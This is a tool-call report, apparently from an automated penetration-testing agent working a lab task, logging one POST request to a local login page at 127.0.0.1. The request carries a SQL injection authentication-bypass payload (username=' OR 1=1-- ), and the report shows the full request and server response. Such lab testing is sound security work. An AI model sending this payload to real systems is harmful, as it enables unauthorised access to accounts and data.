# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: sqli_true_payload_v2
- **Call ID**: 3EbgP9MB99IvfTpYPRkePoEE96V

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=' OR 1=1-- &password=anything123&submit=submit
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32856/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32856/index.php)
[info] request packet (307 bytes):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32856
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 58

username=%27+OR+1%3D1--&password=anything123&submit=submit
[info] remote 127.0.0.1:32856 is open
[info] dns: 179ns, connect: 208.709µs, server: 3.368321ms, total: 4.666425ms
[info] response: HTTP/1.1 200 OK (body size: 23)
[info] response packet [size:339] saved to /home/djx/yakit-projects/temp/http-response-4003960772.txt
[info] response packet (339 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 02:10:55 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=g0376u4kg5351d3ngaip8jio4j; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: text/html; charset=utf-8
Content-Length: 23

{"response":"username"}
``````````

## STDERR

(empty)
